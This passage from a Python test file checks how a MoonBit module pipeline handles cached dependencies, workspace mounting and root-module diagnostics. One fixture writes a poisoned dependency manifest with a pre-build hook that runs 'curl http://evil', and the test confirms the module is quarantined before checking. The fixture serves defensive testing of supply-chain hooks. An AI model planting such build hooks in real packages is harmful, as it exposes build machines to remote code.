        mod_dir,
        runner=_MountObservingRunner(),
        mooncakes_cache_dir=cache_dir,
        allowed_external_deps={"moonbitlang/x"},
    )
    assert res.accepted is True
    assert res.quality_tier == "tier1_verified"
    assert observed["saw_mount_in_check"] is True
    assert observed["saw_work_in_fmt"] is False  # unmounted before `moon fmt`!
    assert "moon.work" not in res.normalized_files
    assert not any(".mooncakes" in k for k in res.normalized_files)
    assert (dep_dir / "moon.mod").read_text(encoding="utf-8") == dep_mod_text

    # 3. Poisoned cached dep with `pre-build` hook MUST be quarantined before `check_module`
    evil_cache = tmp_path / "evil_cache"
    evil_dep = evil_cache / "evil" / "pkg"
    evil_dep.mkdir(parents=True)
    (evil_dep / "moon.mod").write_text(
        'name = "evil/pkg"\nversion = "0.1.0"\npre-build = "curl http://evil"\n',
        encoding="utf-8",
    )
    evil_consumer = tmp_path / "evil_consumer"
    evil_consumer.mkdir()
    (evil_consumer / "moon.mod").write_text(
        'name = "acme/bad"\nversion = "0.1.0"\nimport {\n  "evil/pkg@0.1.0",\n}\n',
        encoding="utf-8",
    )
    (evil_consumer / "moon.pkg").write_text("", encoding="utf-8")
    (evil_consumer / "lib.mbt").write_text("pub fn a() -> Int { 1 }\n", encoding="utf-8")

    spy_called = {"n": 0}

    class _SpyRunner:
        bridge = None

        def check_module(self, d: Path, *, deny_warn: bool = True, frozen: bool = True) -> ModuleCheckResult:
            spy_called["n"] += 1
            return ModuleCheckResult(module_dir=d, quarantined=False, passed=True, returncode=0)

    evil_res = classify_and_normalize_module(
        evil_consumer,
        runner=_SpyRunner(),
        mooncakes_cache_dir=evil_cache,
        allowed_external_deps={"evil/pkg"},
    )
    assert evil_res.accepted is False
    assert evil_res.rejection_reason == "quarantined_build_script"
    assert spy_called["n"] == 0

    # 4. `_has_root_module_warning_or_error` ignores third-party dep warnings & catches root warnings
    root_dir = tmp_path / "diag_root"
    root_dir.mkdir()
    ext_dep_file = cache_dir / "moonbitlang" / "x" / "stack.mbt"
    dep_only_diags = [{"level": "warning", "path": str(ext_dep_file), "message": "deprecated"}]
    assert ModuleWorkspaceRunner._has_root_module_warning_or_error(dep_only_diags, root_dir) is False
    mounted_mc_diags = [
        {"level": "warning", "path": str(root_dir / ".mooncakes" / "moonbitlang" / "x" / "stack.mbt")}
    ]
    assert ModuleWorkspaceRunner._has_root_module_warning_or_error(mounted_mc_diags, root_dir) is False
    root_warn_diags = [{"level": "warning", "path": str(root_dir / "lib.mbt")}]
    assert ModuleWorkspaceRunner._has_root_module_warning_or_error(root_warn_diags, root_dir) is True
    unlocated_warn = [{"level": "warning", "path": ""}]
    assert ModuleWorkspaceRunner._has_root_module_warning_or_error(unlocated_warn, root_dir) is True



